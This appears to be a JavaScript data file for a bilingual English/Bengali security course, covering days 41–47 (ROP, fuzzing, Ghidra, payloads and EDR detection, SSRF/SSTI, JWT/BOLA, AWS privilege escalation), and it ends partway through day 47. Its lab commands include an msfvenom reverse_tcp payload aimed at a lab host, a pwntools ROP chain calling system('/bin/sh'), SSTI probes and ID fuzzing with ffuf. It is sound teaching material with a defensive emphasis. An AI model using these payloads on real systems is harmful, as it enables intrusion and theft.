// Days 41–50 · Advanced track: exploit dev finish, RE, advanced web, API, cloud, mobile, containers
window.DAYS = window.DAYS || [];
window.DAYS.push(
{
 n:41,
 title:{en:"Exploit mitigations and ROP",bn:"এক্সপ্লয়েট প্রতিরক্ষা ও ROP"},
 goal:{en:"Understand modern memory protections and the idea behind return-oriented programming.",bn:"আধুনিক মেমোরি প্রতিরক্ষা এবং রিটার্ন-ওরিয়েন্টেড প্রোগ্রামিংয়ের ধারণা বুঝুন।"},
 pts:[
  {en:"<b>DEP / NX</b> marks the stack non-executable, so you can no longer just run code placed on the stack.",bn:"<b>DEP / NX</b> স্ট্যাককে non-executable করে, তাই স্ট্যাকে রাখা কোড আর সরাসরি চালানো যায় না।"},
  {en:"<b>ASLR</b> randomises memory addresses each run, so you cannot hardcode where code lives.",bn:"<b>ASLR</b> প্রতিবার মেমোরি অ্যাড্রেস এলোমেলো করে, তাই কোড কোথায় আছে তা হার্ডকোড করা যায় না।"},
  {en:"<b>Stack canaries</b> place a secret value before the return address; overwriting it is detected and the program aborts.",bn:"<b>স্ট্যাক ক্যানারি</b> রিটার্ন অ্যাড্রেসের আগে একটি গোপন মান রাখে; এটি বদলালে ধরা পড়ে ও প্রোগ্রাম বন্ধ হয়।"},
  {en:"<b>ROP</b> defeats DEP by chaining tiny existing code snippets (\"gadgets\") that already end in <code>ret</code> — reusing the program's own code.",bn:"<b>ROP</b> ছোট ছোট বিদ্যমান কোড টুকরো (\"গ্যাজেট\") — যেগুলো ইতিমধ্যে <code>ret</code>-এ শেষ হয় — জুড়ে DEP পরাস্ত করে, অর্থাৎ প্রোগ্রামের নিজের কোডই পুনঃব্যবহার করে।"},
  {en:"Leaking one real address usually breaks ASLR; this arms race is why memory-safe languages (Rust) matter.",bn:"একটি আসল অ্যাড্রেস ফাঁস হলেই সাধারণত ASLR ভেঙে যায়; এই দৌড়ই মেমোরি-নিরাপদ ভাষার (Rust) গুরুত্ব বোঝায়।"}
 ],
 dia:{t:"flow",nodes:[{en:"Overflow",bn:"ওভারফ্লো"},{en:"ret to gadget 1",bn:"গ্যাজেট ১-এ ret"},{en:"ret to gadget 2",bn:"গ্যাজেট ২-এ ret",hi:1},{en:"Call system()",bn:"system() কল"}],
  edges:[{en:"control stack",bn:"স্ট্যাক নিয়ন্ত্রণ"},{en:"pop args",bn:"আর্গ pop"},{en:"chain",bn:"চেইন"}],bw:150,gap:80,
  cap:{en:"A ROP chain strings together borrowed instruction snippets so execution stays in already-executable code, side-stepping DEP entirely.",bn:"ROP চেইন ধার করা ইনস্ট্রাকশন টুকরো জুড়ে দেয় যাতে এক্সিকিউশন আগে থেকেই executable কোডে থাকে, ফলে DEP পুরোপুরি এড়ানো যায়।"}},
 cmd:"# Lab only. Inspect protections and find gadgets\nchecksec --file=./vuln        # shows NX, PIE, canary, RELRO\nROPgadget --binary ./vuln | grep ': pop rdi ; ret'\n# pwntools makes ROP chains readable\n# from pwn import *\n# rop = ROP(elf); rop.call('system', [next(elf.search(b'/bin/sh'))])",
 terms:["DEP/NX","ASLR","Stack canary","PIE","ROP","Gadget","checksec","pwntools"],
 lab:{en:"Run checksec on three binaries (a lab target, /bin/ls, and your Day 40 program). Explain which protections each has. On a ret2libc exercise, use ROPgadget to find a 'pop rdi; ret' gadget.",bn:"তিনটি বাইনারিতে (একটি ল্যাব টার্গেট, /bin/ls এবং দিন ৪০-এর প্রোগ্রাম) checksec চালান। প্রতিটির কোন সুরক্ষা আছে ব্যাখ্যা করুন। একটি ret2libc অনুশীলনে ROPgadget দিয়ে 'pop rdi; ret' গ্যাজেট খুঁজুন।"},
 quiz:[
  {q:{en:"Why does ROP exist?",bn:"ROP কেন দরকার হলো?"},a:{en:"To bypass DEP/NX by reusing existing executable code instead of running new code on the stack.",bn:"স্ট্যাকে নতুন কোড না চালিয়ে বিদ্যমান executable কোড পুনঃব্যবহার করে DEP/NX এড়াতে।"}},
  {q:{en:"What single leak often defeats ASLR?",bn:"কোন একটি ফাঁস প্রায়ই ASLR পরাস্ত করে?"},a:{en:"Leaking one real runtime address, which reveals the randomised base of a module.",bn:"একটি আসল রানটাইম অ্যাড্রেস ফাঁস, যা একটি মডিউলের এলোমেলো বেস প্রকাশ করে।"}}
 ]
},
{
 n:42,
 title:{en:"Fuzzing to find vulnerabilities",bn:"দুর্বলতা খুঁজতে ফাজিং"},
 goal:{en:"Use automated fuzzing to discover crashes in software and triage them.",bn:"সফটওয়্যারে ক্র্যাশ খুঁজতে স্বয়ংক্রিয় ফাজিং ব্যবহার করুন এবং সেগুলো যাচাই করুন।"},
 pts:[
  {en:"<b>Fuzzing</b> feeds a program huge amounts of malformed input and watches for crashes or hangs.",bn:"<b>ফাজিং</b> একটি প্রোগ্রামে বিপুল পরিমাণ ত্রুটিপূর্ণ ইনপুট দেয় এবং ক্র্যাশ বা হ্যাং লক্ষ্য রাখে।"},
  {en:"<b>Coverage-guided</b> fuzzers (AFL++, libFuzzer) measure which code paths run and evolve inputs to reach new ones.",bn:"<b>কভারেজ-গাইডেড</b> ফাজার (AFL++, libFuzzer) মাপে কোন কোড পাথ চলছে এবং নতুন পাথে পৌঁছাতে ইনপুট বিবর্তিত করে।"},
  {en:"<b>Sanitizers</b> (ASan, UBSan) turn silent memory bugs into loud, debuggable crashes.",bn:"<b>স্যানিটাইজার</b> (ASan, UBSan) নীরব মেমোরি বাগকে জোরালো, ডিবাগযোগ্য ক্র্যাশে রূপ দেয়।"},
  {en:"<b>Triage</b>: deduplicate crashes, minimise the input, and judge exploitability.",bn:"<b>ট্রায়াজ</b>: ক্র্যাশ ডিডুপ্লিকেট করুন, ইনপুট ছোট করুন এবং এক্সপ্লয়েটযোগ্যতা বিচার করুন।"},
  {en:"Fuzzing finds real CVEs; responsible researchers report them privately through coordinated disclosure.",bn:"ফাজিং আসল CVE খুঁজে দেয়; দায়িত্বশীল গবেষকরা সমন্বিত ডিসক্লোজারের মাধ্যমে গোপনে জানান।"}
 ],
 dia:{t:"cycle",items:[{en:"Seed inputs",bn:"সিড ইনপুট"},{en:"Mutate",bn:"মিউটেট"},{en:"Run + measure coverage",bn:"চালানো + কভারেজ মাপা",hi:1},{en:"Keep interesting inputs",bn:"আকর্ষণীয় ইনপুট রাখা"},{en:"Save crashes",bn:"ক্র্যাশ সংরক্ষণ"}],center:{en:"Coverage-guided fuzzing",bn:"কভারেজ-গাইডেড ফাজিং"},
  cap:{en:"The fuzzer keeps inputs that reach new code and mutates them further, steadily driving deeper into the program until something breaks.",bn:"ফাজার নতুন কোডে পৌঁছানো ইনপুট রাখে ও আরও মিউটেট করে, ক্রমে প্রোগ্রামের গভীরে গিয়ে কিছু ভাঙা পর্যন্ত চালিয়ে যায়।"}},
 cmd:"# Lab: fuzz a small C parser with AFL++\n# Instrument the build\nCC=afl-cc afl-cc -fsanitize=address -o target_fuzz target.c\n# Create a seed input, then fuzz\nmkdir in out; echo \"hello\" > in/seed\nafl-fuzz -i in -o out -- ./target_fuzz @@\n# Replay a saved crash under the sanitizer\n./target_fuzz out/default/crashes/id:000000*",
 terms:["Fuzzing","Coverage-guided","AFL++","libFuzzer","ASan","Corpus","Minimisation","Triage"],
 lab:{en:"Write a tiny C program that parses a string and has a deliberate off-by-one bug. Build it with AFL++ and ASan, fuzz it, and show the crash. Minimise the crashing input to the smallest reproducer.",bn:"একটি ছোট C প্রোগ্রাম লিখুন যা একটি স্ট্রিং পার্স করে ও ইচ্ছাকৃত off-by-one বাগ আছে। AFL++ ও ASan দিয়ে বিল্ড করে ফাজ করুন এবং ক্র্যাশ দেখান। ক্র্যাশকারী ইনপুটকে সবচেয়ে ছোট রিপ্রোডিউসারে নামান।"},
 quiz:[
  {q:{en:"What does coverage guidance add to fuzzing?",bn:"কভারেজ গাইডেন্স ফাজিংয়ে কী যোগ করে?"},a:{en:"It keeps inputs that reach new code paths, so the fuzzer explores far more of the program.",bn:"এটি নতুন কোড পাথে পৌঁছানো ইনপুট রাখে, ফলে ফাজার প্রোগ্রামের অনেক বেশি অংশ খোঁজে।"}},
  {q:{en:"Why run a fuzzer with AddressSanitizer?",bn:"AddressSanitizer দিয়ে ফাজার চালানো কেন?"},a:{en:"It detects memory errors that would otherwise not crash, surfacing more real bugs.",bn:"এটি এমন মেমোরি ত্রুটি ধরে যা না হলে ক্র্যাশ করত না, ফলে আরও আসল বাগ বেরিয়ে আসে।"}}
 ]
},
{
 n:43,
 title:{en:"Reverse engineering with Ghidra",bn:"Ghidra দিয়ে রিভার্স ইঞ্জিনিয়ারিং"},
 goal:{en:"Take an unknown binary apart to understand what it does, without source code.",bn:"সোর্স কোড ছাড়াই একটি অজানা বাইনারি বিশ্লেষণ করে এটি কী করে তা বুঝুন।"},
 pts:[
  {en:"<b>Static RE</b> reads the compiled code; <b>dynamic RE</b> runs it under a debugger and watches behaviour.",bn:"<b>স্ট্যাটিক RE</b> কম্পাইল করা কোড পড়ে; <b>ডায়নামিক RE</b> ডিবাগারে চালিয়ে আচরণ দেখে।"},
  {en:"<b>Ghidra</b> (free, by the NSA) disassembles and <i>decompiles</i> binaries into readable C-like pseudocode.",bn:"<b>Ghidra</b> (ফ্রি, NSA-র তৈরি) বাইনারি ডিসঅ্যাসেম্বল করে এবং পঠনযোগ্য C-সদৃশ সিউডোকোডে <i>ডিকম্পাইল</i> করে।"},
  {en:"Start from <b>strings, imports and the entry point</b>; rename functions and variables as you understand them.",bn:"<b>strings, imports ও এন্ট্রি পয়েন্ট</b> থেকে শুরু করুন; যা বোঝেন সেই অনুযায়ী ফাংশন ও ভেরিয়েবলের নাম বদলান।"},
  {en:"Use RE to analyse malware, audit closed-source software, find bugs, and verify how a protocol really works.",bn:"ম্যালওয়্যার বিশ্লেষণ, ক্লোজড-সোর্স সফটওয়্যার অডিট, বাগ খোঁজা এবং একটি প্রোটোকল আসলে কীভাবে কাজ করে তা যাচাইয়ে RE ব্যবহার করুন।"},
  {en:"Respect licences and law: reverse engineering may be restricted by software agreements in some cases.",bn:"লাইসেন্স ও আইন মানুন: কিছু ক্ষেত্রে সফটওয়্যার চুক্তি রিভার্স ইঞ্জিনিয়ারিং সীমিত করতে পারে।"}
 ],
 dia:{t:"flow",nodes:[{en:"Unknown binary",bn:"অজানা বাইনারি"},{en:"Disassemble",bn:"ডিসঅ্যাসেম্বল"},{en:"Decompile",bn:"ডিকম্পাইল"},{en:"Annotate + understand",bn:"টীকা + বোঝা",hi:1},{en:"Behaviour explained",bn:"আচরণ ব্যাখ্যা"}],
  edges:[{en:"bytes to asm",bn:"বাইট থেকে asm"},{en:"asm to C",bn:"asm থেকে C"},{en:"rename",bn:"নাম বদল"},{en:"report",bn:"রিপোর্ট"}],bw:140,gap:80,
  cap:{en:"Ghidra's decompiler turns raw machine code back into readable pseudocode; your job is to annotate it until its purpose is clear.",bn:"Ghidra-র ডিকম্পাইলার কাঁচা মেশিন কোডকে পঠনযোগ্য সিউডোকোডে ফেরায়; আপনার কাজ এতে টীকা দেওয়া যতক্ষণ না উদ্দেশ্য স্পষ্ট হয়।"}},
 cmd:"# Open a binary in Ghidra (GUI) or run headless analysis\nanalyzeHeadless ~/projects demo -import ./crackme -postScript ListFunctions.java\n# Quick triage before Ghidra\nfile crackme\nstrings -n 6 crackme | less\nnm -D crackme 2>/dev/null   # dynamic symbols\nltrace ./crackme            # library calls at runtime (lab)",
 terms:["Disassembly","Decompiler","Ghidra","IDA","Entry point","Cross-reference","ltrace","Crackme"],
 lab:{en:"Download a beginner 'crackme' from crackmes.one. In Ghidra, find the function that checks the password, read the decompiled logic, and recover a valid key — without brute force.",bn:"crackmes.one থেকে একটি শিক্ষানবিশ 'crackme' নামান। Ghidra-তে পাসওয়ার্ড যাচাইয়ের ফাংশন খুঁজুন, ডিকম্পাইল করা লজিক পড়ুন এবং ব্রুট ফোর্স ছাড়াই একটি বৈধ কী বের করুন।"},
 quiz:[
  {q:{en:"Difference between a disassembler and a decompiler?",bn:"ডিসঅ্যাসেম্বলার ও ডিকম্পাইলারের পার্থক্য?"},a:{en:"A disassembler shows assembly; a decompiler reconstructs higher-level pseudocode from it.",bn:"ডিসঅ্যাসেম্বলার অ্যাসেম্বলি দেখায়; ডিকম্পাইলার তা থেকে উচ্চস্তরের সিউডোকোড পুনর্গঠন করে।"}},
  {q:{en:"Why start RE with strings and imports?",bn:"RE strings ও imports দিয়ে শুরু কেন?"},a:{en:"They cheaply hint at what the program does (files, URLs, APIs) before you read any code.",bn:"কোনো কোড পড়ার আগেই এগুলো সস্তায় ইঙ্গিত দেয় প্রোগ্রামটি কী করে (ফাইল, URL, API)।"}}
 ]
},
{
 n:44,
 title:{en:"Payloads, shellcode and evading detection",bn:"পেলোড, শেলকোড ও শনাক্তকরণ এড়ানো"},
 goal:{en:"Understand how offensive payloads are built and, crucially, how defenders detect them.",bn:"আক্রমণাত্মক পেলোড কীভাবে তৈরি হয় এবং সবচেয়ে গুরুত্বপূর্ণভাবে ডিফেন্ডাররা কীভাবে শনাক্ত করে তা বুঝুন।"},
 pts:[
  {en:"A <b>payload</b> is the code that runs after exploitation; <b>shellcode</b> is a compact machine-code payload.",bn:"<b>পেলোড</b> হলো এক্সপ্লয়টেশনের পর চলা কোড; <b>শেলকোড</b> একটি সংক্ষিপ্ত মেশিন-কোড পেলোড।"},
  {en:"<b>msfvenom</b> generates payloads for study; staged vs stageless changes how much is sent at once.",bn:"<b>msfvenom</b> অধ্যয়নের জন্য পেলোড তৈরি করে; staged বনাম stageless একবারে কতটা পাঠানো হয় তা বদলায়।"},
  {en:"<b>Why evasion exists</b>: attackers try to bypass antivirus and EDR. Red teams study this to test defences; this course covers it to <i>detect</i> it.",bn:"<b>ইভেশন কেন আছে</b>: আক্রমণকারীরা অ্যান্টিভাইরাস ও EDR এড়াতে চায়। রেড টিম প্রতিরক্ষা পরীক্ষায় এটি অধ্যয়ন করে; এই কোর্স এটি <i>শনাক্ত</i> করতে শেখায়।"},
  {en:"<b>How defenders catch it</b>: EDR watches behaviour (process injection, suspicious child processes, LOLBins), not just file signatures. AMSI inspects scripts in memory.",bn:"<b>ডিফেন্ডাররা কীভাবে ধরে</b>: EDR শুধু ফাইল সিগনেচার নয়, আচরণ দেখে (প্রসেস ইনজেকশন, সন্দেহজনক চাইল্ড প্রসেস, LOLBins)। AMSI মেমোরিতে স্ক্রিপ্ট পরীক্ষা করে।"},
  {en:"<b>Defensive takeaway</b>: signature-only AV is weak; layered behaviour-based detection, logging and application allow-listing are what actually stop modern payloads.",bn:"<b>প্রতিরক্ষামূলক শিক্ষা</b>: শুধু সিগনেচার-ভিত্তিক AV দুর্বল; স্তরভিত্তিক আচরণ-শনাক্তকরণ, লগিং ও অ্যাপ্লিকেশন অ্যালাউ-লিস্টিংই আধুনিক পেলোড থামায়।"}
 ],
 dia:{t:"flow",nodes:[{en:"Payload runs",bn:"পেলোড চলে"},{en:"Process injection",bn:"প্রসেস ইনজেকশন"},{en:"EDR behaviour sensor",bn:"EDR আচরণ সেন্সর",hi:1},{en:"Alert + block",bn:"অ্যালার্ট + ব্লক"}],
  edges:[{en:"in memory",bn:"মেমোরিতে"},{en:"suspicious API",bn:"সন্দেহজনক API"},{en:"telemetry",bn:"টেলিমেট্রি"}],bw:150,gap:80,
  cap:{en:"Modern detection watches what a payload does (injecting into another process, spawning cmd from Office) rather than only what its bytes look like.",bn:"আধুনিক শনাক্তকরণ পেলোডের বাইট কেমন তা নয়, এটি কী করে (অন্য প্রসেসে ইনজেকশন, Office থেকে cmd চালু) তা দেখে।"}},
 cmd:"# Study payload structure in your lab (do not deploy against others)\nmsfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=192.168.56.1 LPORT=4444 -f exe -o demo.exe\nmsfvenom --list payloads | head\n# Defender side: hunt for the behaviour\n# Sysmon 1 (process create), 8 (CreateRemoteThread), 10 (process access)\nGet-WinEvent -LogName 'Microsoft-Windows-Sysmon/Operational' |\n  Where {$_.Id -in 8,10} | Select -First 20",
 terms:["Payload","Shellcode","msfvenom","Process injection","EDR","AMSI","LOLBin","Behaviour detection"],
 lab:{en:"In your lab, generate a test payload, run it on a VM with Sysmon, and find the telemetry it produces (process creation, injection, network). Write two detection ideas a SOC could use. Focus the write-up on detection, not evasion.",bn:"ল্যাবে একটি টেস্ট পেলোড তৈরি করুন, Sysmon সহ একটি ভিএম-এ চালান এবং এটি যে টেলিমেট্রি তৈরি করে (প্রসেস তৈরি, ইনজেকশন, নেটওয়ার্ক) খুঁজুন। SOC ব্যবহার করতে পারে এমন দুটি শনাক্তকরণ ধারণা লিখুন। রাইট-আপে ইভেশন নয়, শনাক্তকরণে জোর দিন।"},
 quiz:[
  {q:{en:"Why is signature-only antivirus insufficient today?",bn:"আজকের দিনে শুধু সিগনেচার-ভিত্তিক অ্যান্টিভাইরাস কেন যথেষ্ট নয়?"},a:{en:"Attackers trivially change bytes; behaviour-based detection catches what the code does instead.",bn:"আক্রমণকারীরা সহজেই বাইট বদলায়; আচরণ-ভিত্তিক শনাক্তকরণ কোড কী করে তা ধরে।"}},
  {q:{en:"What is a LOLBin?",bn:"LOLBin কী?"},a:{en:"A legitimate built-in binary (e.g. certutil, mshta) abused by attackers to blend in with normal activity.",bn:"একটি বৈধ বিল্ট-ইন বাইনারি (যেমন certutil, mshta) যা আক্রমণকারীরা স্বাভাবিক কাজের সঙ্গে মিশে যেতে অপব্যবহার করে।"}}
 ]
},
{
 n:45,
 title:{en:"Advanced web: SSRF, deserialization, SSTI",bn:"অ্যাডভান্সড ওয়েব: SSRF, ডিসিরিয়ালাইজেশন, SSTI"},
 goal:{en:"Exploit and fix three high-impact web flaws beyond the basics of days 20–21.",bn:"দিন ২০–২১-এর মৌলিক বিষয়ের বাইরে তিনটি উচ্চ-প্রভাব ওয়েব ত্রুটি এক্সপ্লয়েট ও সমাধান করুন।"},
 pts:[
  {en:"<b>SSRF</b>: the server fetches a URL you control, so you reach internal services or the cloud metadata endpoint (169.254.169.254).",bn:"<b>SSRF</b>: সার্ভার আপনার নিয়ন্ত্রিত একটি URL আনে, ফলে আপনি ভেতরের সার্ভিস বা ক্লাউড মেটাডেটা এন্ডপয়েন্টে (169.254.169.254) পৌঁছান।"},
  {en:"<b>Insecure deserialization</b>: untrusted serialized objects are rebuilt into live objects, sometimes leading to remote code execution.",bn:"<b>অনিরাপদ ডিসিরিয়ালাইজেশন</b>: অবিশ্বস্ত সিরিয়ালাইজড অবজেক্ট আবার লাইভ অবজেক্টে রূপ নেয়, কখনো রিমোট কোড এক্সিকিউশন ঘটায়।"},
  {en:"<b>SSTI</b>: user input reaches a template engine, so <code>{{7*7}}</code> becomes 49 — and can become code execution.",bn:"<b>SSTI</b>: ইউজার ইনপুট টেমপ্লেট ইঞ্জিনে পৌঁছায়, তাই <code>{{7*7}}</code> হয়ে যায় 49 — এবং কোড এক্সিকিউশনেও রূপ নিতে পারে।"},
  {en:"<b>Fixes</b>: allow-list outbound URLs and block metadata IPs (SSRF); never deserialize untrusted data, use safe formats like JSON; never feed user input into templates, sandbox the engine.",bn:"<b>সমাধান</b>: আউটবাউন্ড URL অ্যালাউ-লিস্ট করুন ও মেটাডেটা IP ব্লক করুন (SSRF); অবিশ্বস্ত ডেটা ডিসিরিয়ালাইজ করবেন না, JSON-এর মতো নিরাপদ ফরম্যাট ব্যবহার করুন; ইউজার ইনপুট টেমপ্লেটে দেবেন না, ইঞ্জিন স্যান্ডবক্স করুন।"},
  {en:"These power many real breaches (Capital One's 2019 breach involved SSRF to cloud metadata).",bn:"এগুলো বহু আসল লঙ্ঘনের মূলে (ক্যাপিটাল ওয়ানের ২০১৯ লঙ্ঘনে ক্লাউড মেটাডেটায় SSRF জড়িত ছিল)।"}
 ],
 dia:{t:"seq",actors:[{en:"Attacker",bn:"আক্রমণকারী"},{en:"Vulnerable server",bn:"দুর্বল সার্ভার"},{en:"Cloud metadata",bn:"ক্লাউড মেটাডেটা"}],col:220,msgs:[
  {f:0,t:1,l:{en:"url=http://169.254.169.254/...",bn:"url=http://169.254.169.254/..."}},
  {f:1,t:2,l:{en:"Server fetches it",bn:"সার্ভার আনে"},hi:1},
  {f:2,t:1,l:{en:"Temporary cloud credentials",bn:"অস্থায়ী ক্লাউড ক্রেডেনশিয়াল"},hi:1},
  {f:1,t:0,l:{en:"Response leaks creds",bn:"রেসপন্সে ক্রেডেনশিয়াল ফাঁস"}}],
  cap:{en:"SSRF turns the trusted server into the attacker's proxy; blocking the metadata IP and using IMDSv2 breaks this exact chain.",bn:"SSRF বিশ্বস্ত সার্ভারকে আক্রমণকারীর প্রক্সিতে পরিণত করে; মেটাডেটা IP ব্লক ও IMDSv2 ব্যবহার এই শৃঙ্খলটি ভাঙে।"}},
 cmd:"# Lab: PortSwigger Web Security Academy labs cover each of these\n# SSTI quick probe (lab)\n{{7*7}}  ${7*7}  #{7*7}\n# Safer code examples\n# Python: json.loads(data)         # not pickle.loads(data)\n# SSRF fix: validate and allow-list host before fetching\n# AWS: enforce IMDSv2 so metadata needs a session token",
 terms:["SSRF","IMDSv2","Deserialization","Gadget chain","SSTI","Template engine","Allow-list","RCE"],
 lab:{en:"Complete one SSRF and one SSTI lab on PortSwigger. For the SSRF lab, reach an internal-only endpoint; write how an allow-list would have blocked you. For SSTI, escalate from {{7*7}} to reading a server file in the lab.",bn:"PortSwigger-এ একটি SSRF ও একটি SSTI ল্যাব শেষ করুন। SSRF ল্যাবে একটি শুধু-ভেতরের এন্ডপয়েন্টে পৌঁছান; একটি অ্যালাউ-লিস্ট কীভাবে আটকাত লিখুন। SSTI-তে {{7*7}} থেকে বাড়িয়ে ল্যাবে একটি সার্ভার ফাইল পড়ুন।"},
 quiz:[
  {q:{en:"How does SSRF lead to cloud account compromise?",bn:"SSRF কীভাবে ক্লাউড অ্যাকাউন্ট দখলে নিয়ে যায়?"},a:{en:"The server fetches the metadata endpoint and returns temporary IAM credentials to the attacker.",bn:"সার্ভার মেটাডেটা এন্ডপয়েন্ট আনে এবং অস্থায়ী IAM ক্রেডেনশিয়াল আক্রমণকারীকে ফেরত দেয়।"}},
  {q:{en:"Safest fix for insecure deserialization?",bn:"অনিরাপদ ডিসিরিয়ালাইজেশনের সবচেয়ে নিরাপদ সমাধান?"},a:{en:"Do not deserialize untrusted data at all; use a simple data format like JSON with strict schemas.",bn:"অবিশ্বস্ত ডেটা একেবারেই ডিসিরিয়ালাইজ করবেন না; কড়া স্কিমা সহ JSON-এর মতো সরল ফরম্যাট ব্যবহার করুন।"}}
 ]
},
{
 n:46,
 title:{en:"API security: REST, JWT and OAuth",bn:"API সিকিউরিটি: REST, JWT ও OAuth"},
 goal:{en:"Test modern APIs for the access-control and token flaws that dominate today's breaches.",bn:"আজকের লঙ্ঘনে প্রধান অ্যাক্সেস-কন্ট্রোল ও টোকেন ত্রুটিগুলোর জন্য আধুনিক API পরীক্ষা করুন।"},
 pts:[
  {en:"<b>APIs are the new front door</b>. The OWASP API Top 10 is led by broken object-level authorisation (BOLA) — API-level IDOR.",bn:"<b>API-ই নতুন সদর দরজা</b>। OWASP API Top 10-এর শীর্ষে ব্রোকেন অবজেক্ট-লেভেল অথরাইজেশন (BOLA) — API-স্তরের IDOR।"},
  {en:"<b>JWT</b> carries claims signed by the server. Classic flaws: <code>alg:none</code>, weak HMAC secrets, not verifying the signature.",bn:"<b>JWT</b> সার্ভার-স্বাক্ষরিত ক্লেইম বহন করে। ক্লাসিক ত্রুটি: <code>alg:none</code>, দুর্বল HMAC সিক্রেট, সিগনেচার যাচাই না করা।"},
  {en:"<b>OAuth 2.0 / OIDC</b> flaws: redirect-URI manipulation, missing state (CSRF), token leakage, over-broad scopes.",bn:"<b>OAuth 2.0 / OIDC</b> ত্রুটি: redirect-URI কারসাজি, state অনুপস্থিত (CSRF), টোকেন ফাঁস, অতিরিক্ত বিস্তৃত স্কোপ।"},
  {en:"<b>Also test</b>: mass assignment, lack of rate limiting, excessive data exposure, and unprotected documentation (Swagger).",bn:"<b>আরও পরীক্ষা</b>: মাস অ্যাসাইনমেন্ট, রেট লিমিট না থাকা, অতিরিক্ত ডেটা প্রকাশ এবং অরক্ষিত ডকুমেন্টেশন (Swagger)।"},
  {en:"<b>Fixes</b>: check ownership server-side on every object, verify JWT signature and <code>alg</code>, validate redirect URIs, apply least-privilege scopes and rate limits.",bn:"<b>সমাধান</b>: প্রতিটি অবজেক্টে সার্ভারে মালিকানা যাচাই, JWT সিগনেচার ও <code>alg</code> যাচাই, redirect URI ভ্যালিডেট, লিস্ট-প্রিভিলেজ স্কোপ ও রেট লিমিট।"}
 ],
 dia:{t:"flow",nodes:[{en:"GET /api/orders/1001",bn:"GET /api/orders/1001"},{en:"Change to 1002",bn:"1002-তে বদল"},{en:"No ownership check",bn:"মালিকানা যাচাই নেই",hi:1},{en:"Other user's order",bn:"অন্যের অর্ডার"}],
  edges:[{en:"your order",bn:"আপনার অর্ডার"},{en:"guess ID",bn:"ID অনুমান"},{en:"server trusts it",bn:"সার্ভার বিশ্বাস করে"}],bw:150,gap:80,
  cap:{en:"BOLA is IDOR at the API layer: the server returns any object by ID without checking who owns it. The fix is one ownership check per request.",bn:"BOLA হলো API স্তরে IDOR: সার্ভার কে মালিক তা না দেখে ID দিয়ে যেকোনো অবজেক্ট ফেরত দেয়। সমাধান প্রতিটি রিকোয়েস্টে একটি মালিকানা যাচাই।"}},
 cmd:"# Decode a JWT (never trust its contents without verifying the signature)\necho $JWT | cut -d. -f2 | base64 -d 2>/dev/null; echo\n# Lab testing tools\n# - Burp Suite + the JWT Editor extension\n# - ffuf / Postman for BOLA by iterating IDs (your own test API)\nffuf -u https://lab.local/api/orders/FUZZ -w ids.txt -H \"Authorization: Bearer $JWT\"",
 terms:["BOLA","BFLA","JWT","alg:none","OAuth 2.0","OIDC","Redirect URI","Mass assignment"],
 lab:{en:"Stand up a small vulnerable API (for example crAPI or VAmPI). Find a BOLA by changing an object ID, and tamper with a JWT to see if the server verifies it. Write the server-side fix for each.",bn:"একটি ছোট দুর্বল API চালু করুন (যেমন crAPI বা VAmPI)। একটি অবজেক্ট ID বদলে BOLA খুঁজুন এবং সার্ভার JWT যাচাই করে কিনা দেখতে এটি পরিবর্তন করুন। প্রতিটির সার্ভার-সাইড সমাধান লিখুন।"},
 quiz:[
  {q:{en:"What is BOLA and why is it number one?",bn:"BOLA কী এবং এটি শীর্ষে কেন?"},a:{en:"Broken object-level authorisation — the server returns objects without checking ownership; it is extremely common and easy to exploit.",bn:"ব্রোকেন অবজেক্ট-লেভেল অথরাইজেশন — সার্ভার মালিকানা যাচাই ছাড়াই অবজেক্ট ফেরত দেয়; এটি খুব সাধারণ ও সহজে এক্সপ্লয়েটযোগ্য।"}},
  {q:{en:"Why is the JWT alg:none flaw dangerous?",bn:"JWT alg:none ত্রুটি কেন বিপজ্জনক?"},a:{en:"If the server accepts it, tokens need no valid signature, so anyone can forge claims.",bn:"সার্ভার গ্রহণ করলে টোকেনে বৈধ সিগনেচার লাগে না, তাই যে কেউ ক্লেইম জাল করতে পারে।"}}
 ]
},
{
 n:47,
 title:{en:"Cloud attack and defence: AWS",bn:"ক্লাউড আক্রমণ ও প্রতিরক্ষা: AWS"},
 goal:{en:"Move from a foothold to higher privilege in a cloud account, and apply the controls that stop it.",bn:"একটি ক্লাউড অ্যাকাউন্টে ফুটহোল্ড থেকে উচ্চতর প্রিভিলেজে যান এবং যে কন্ট্রোল এটি থামায় তা প্রয়োগ করুন।"},
 pts:[
  {en:"Builds on Day 28. In the cloud, <b>IAM is the terrain</b> — most escalation is permission abuse, not memory bugs.",bn:"দিন ২৮-এর উপর ভিত্তি করে। ক্লাউডে <b>IAM-ই ভূখণ্ড</b> — বেশিরভাগ এস্কেলেশন অনুমতির অপব্যবহার, মেমোরি বাগ নয়।"},
  {en:"<b>Initial access</b>: leaked keys in code/CI, SSRF to metadata (Day 45), public snapshots, exposed buckets.",bn:"<b>প্রাথমিক অ্যাক্সেস</b>: কোড/CI-তে ফাঁস হওয়া কী, মেটাডেটায় SSRF (দিন ৪৫), পাবলিক স্ন্যাপশট, উন্মুক্ত বাকেট।"},
  {en:"<b>IAM privesc</b>: dangerous permissions like <code>iam:CreatePolicyVersion</code>, <code>iam:PassRole</code>, or attaching admin policies.",bn:"<b>IAM privesc</b>: বিপজ্জনক অনুমতি যেমন <code>iam:CreatePolicyVersion</code>, <code>iam:PassRole</code>, বা অ্যাডমিন পলিসি যুক্ত করা।"},
  {en:"<b>Tools</b>: enumerate your own account with Pacu, ScoutSuite, Prowler, and the CloudGoat training range.",bn:"<b>টুল</b>: নিজের অ্যাকাউন্ট এনুমারেট করুন Pacu, ScoutSuite, Prowler ও CloudGoat ট্রেনিং রেঞ্জ দিয়ে।"},
  {en:"<b>Defence</b>: least-privilege IAM, no long-lived keys (use roles/SSO), SCPs, GuardDuty, and CloudTrail alerting on IAM changes.",bn:"<b>প্রতিরক্ষা</b>: লিস্ট-প্রিভিলেজ IAM, দীর্ঘমেয়াদি কী নয় (রোল/SSO), SCP, GuardDuty এবং IAM পরিবর্তনে CloudTrail অ্যালার্ট।"}
 ],
 dia:{t:"flow",nodes:[{en:"Leaked IAM key",bn:"ফাঁস হওয়া IAM কী"},{en:"Enumerate permissions",bn:"অনুমতি এনুমারেট"},{en:"Find privesc path",bn:"privesc পথ খোঁজা",hi:1},{en:"Assume admin role",bn:"অ্যাডমিন রোল নেওয়া"},{en:"Account control",bn:"অ্যাকাউন্ট নিয়ন্ত্রণ"}],
  edges:[{en:"aws configure",bn:"aws configure"},{en:"enumerate",bn:"এনুমারেট"},{en:"PassRole",bn:"PassRole"},{en:"full",bn:"সম্পূর্ণ"}],bw:140,gap:78,
